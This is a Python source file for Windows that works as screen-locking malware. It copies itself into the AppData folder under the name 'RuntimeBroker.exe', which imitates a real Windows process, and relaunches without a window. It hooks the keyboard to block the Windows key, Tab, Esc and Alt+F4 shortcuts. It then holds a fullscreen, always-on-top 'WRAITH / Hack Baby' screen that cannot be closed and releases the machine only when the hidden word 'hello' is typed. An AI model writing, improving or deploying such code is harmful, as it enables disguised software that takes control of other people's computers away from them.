import ctypes
from ctypes import wintypes
import tkinter as tk
import os
import sys
import shutil
import subprocess

ENV_VAR = "AppData"                    
TARGET_NAME = "RuntimeBroker.exe"      
SUB_FOLDER = "Microsoft\\Windows\\Runtime"  

def get_target_path():
    base = os.environ.get(ENV_VAR)
    if not base:
        base = os.environ.get("TEMP", os.path.expanduser("~"))
    folder = os.path.join(base, SUB_FOLDER)
    os.makedirs(folder, exist_ok=True)
    return os.path.join(folder, TARGET_NAME)

def self_copy_and_relaunch():
    target = get_target_path()
    current = os.path.abspath(sys.executable if getattr(sys, "frozen", False) else sys.argv[0])

    if os.path.abspath(current).lower() == os.path.abspath(target).lower():
        return False

    try:
        if not (os.path.exists(target) and os.path.samefile(current, target)):
            shutil.copy2(current, target)

        creationflags = 0
        if os.name == "nt":
            creationflags = subprocess.CREATE_NO_WINDOW
        subprocess.Popen([target], creationflags=creationflags, close_fds=True)
        return True
    except Exception as e:
        print(f"[!] Self-copy failed: {e}")
        return False

if self_copy_and_relaunch():
    sys.exit(0)
# ---------------------------------------

user32 = ctypes.WinDLL('user32', use_last_error=True)
kernel32 = ctypes.WinDLL('kernel32', use_last_error=True)

WH_KEYBOARD_LL = 13
WM_KEYDOWN = 0x0100
WM_SYSKEYDOWN = 0x0104

class KBDLLHOOKSTRUCT(ctypes.Structure):
    _fields_ = [
        ("vkCode", wintypes.DWORD),
        ("scanCode", wintypes.DWORD),
        ("flags", wintypes.DWORD),
        ("time", wintypes.DWORD),
        ("dwExtraInfo", ctypes.POINTER(ctypes.c_ulong))
    ]

HOOKPROC = ctypes.WINFUNCTYPE(ctypes.c_long, ctypes.c_int, wintypes.WPARAM, wintypes.LPARAM)

BLOCKED_VK = {
    0x5B, 0x5C,   # Win keys
    0x09,          # Tab
    0x1B,          # Esc
    0x73,          # F4
    0x4C,          # L
}

def low_level_keyboard_proc(nCode, wParam, lParam):
    if nCode == 0:
        kb = ctypes.cast(lParam, ctypes.POINTER(KBDLLHOOKSTRUCT)).contents
        vk = kb.vkCode

        if vk == 0x73 and (user32.GetAsyncKeyState(0x12) & 0x8000):
            return 1
        if vk == 0x4C:
            if (user32.GetAsyncKeyState(0x5B) & 0x8000) or (user32.GetAsyncKeyState(0x5C) & 0x8000):
                return 1
        if vk == 0x1B:
            if (user32.GetAsyncKeyState(0x11) & 0x8000) or (user32.GetAsyncKeyState(0x10) & 0x8000):
                return 1
        if vk in (0x5B, 0x5C):
            return 1
        if vk == 0x09:
            if user32.GetAsyncKeyState(0x12) & 0x8000:
                return 1

    return user32.CallNextHookEx(None, nCode, wParam, lParam)

hook_proc_ref = HOOKPROC(low_level_keyboard_proc)

WH_MOUSE_LL = 14

class MSLLHOOKSTRUCT(ctypes.Structure):
    _fields_ = [
        ("pt", wintypes.POINT),
        ("mouseData", wintypes.DWORD),
        ("flags", wintypes.DWORD),
        ("time", wintypes.DWORD),
        ("dwExtraInfo", ctypes.POINTER(ctypes.c_ulong))
    ]

MOUSEPROC = ctypes.WINFUNCTYPE(ctypes.c_long, ctypes.c_int, wintypes.WPARAM, wintypes.LPARAM)

def low_level_mouse_proc(nCode, wParam, lParam):
    if nCode == 0:
        return 1
    return user32.CallNextHookEx(None, nCode, wParam, lParam)

mouse_proc_ref = MOUSEPROC(low_level_mouse_proc)

def install_mouse_hook():
    return user32.SetWindowsHookExW(
        WH_MOUSE_LL, mouse_proc_ref,
        kernel32.GetModuleHandleW(None), 0
    )

def install_hook():
    hook = user32.SetWindowsHookExW(
        WH_KEYBOARD_LL,
        hook_proc_ref,
        kernel32.GetModuleHandleW(None),
        0
    )
    if not hook:
        err = ctypes.get_last_error()
        print(f"Failed Install Hook {err}")
        return None
    return hook

root = tk.Tk()
root.title("WRAITH")
root.wm_attributes("-toolwindow", True)
root.configure(bg="black")
root.attributes("-fullscreen", True)
root.attributes("-topmost", True)
root.protocol("WM_DELETE_WINDOW", lambda: None)

terminal = tk.Text(root, bg="#050505", fg="#00ff41",
                   insertbackground="#00ff41",
                   font=("Courier New", 15),
                   relief="flat", borderwidth=0, wrap="word")
terminal.pack(fill="both", expand=True, padx=35, pady=35)
terminal.config(state="disabled")

message = r"""
 __        ___    ____  _____ _   _
 \ \      / / \  |  _ \|_   _| | | |
  \ \ /\ / / _ \ | |_) | | | | |_| |
   \ V  V / ___ \|  _ <  | | |  _  |
    \_/\_/_/   \_\_| \_\ |_| |_| |_|

          Hack Baby
================================================
"""

def display():
    terminal.config(state="normal")
    terminal.insert("end", message)
    terminal.config(state="disabled")

display()

typed_buffer = ""
EXIT_WORD = "hello"

def on_key(event):
    global typed_buffer
    char = event.char
    if char and char.isprintable():
        typed_buffer += char.lower()
        if len(typed_buffer) > len(EXIT_WORD):
            typed_buffer = typed_buffer[-len(EXIT_WORD):]
        if typed_buffer == EXIT_WORD:
            unlock_and_exit()
    return "break"

def unlock_and_exit():
    if hook_handle:
        user32.UnhookWindowsHookEx(hook_handle)
    terminal.config(state="normal")
    terminal.insert("end", "\n\n[+] Exit phrase detected. Unlocking...\n")
    terminal.see("end")
    terminal.config(state="disabled")
    root.after(400, root.destroy)

root.bind("<Key>", on_key)
root.bind("<Alt-F4>", lambda e: "break")

hook_handle = install_hook()
if not hook_handle:
    print("Failed Install Hook")

def keep_focus():
    try:
        root.focus_force()
        root.lift()
        root.attributes("-topmost", True)
    except Exception:
        pass
    root.after(500, keep_focus)

keep_focus()
root.mainloop()

if hook_handle:
    user32.UnhookWindowsHookEx(hook_handle)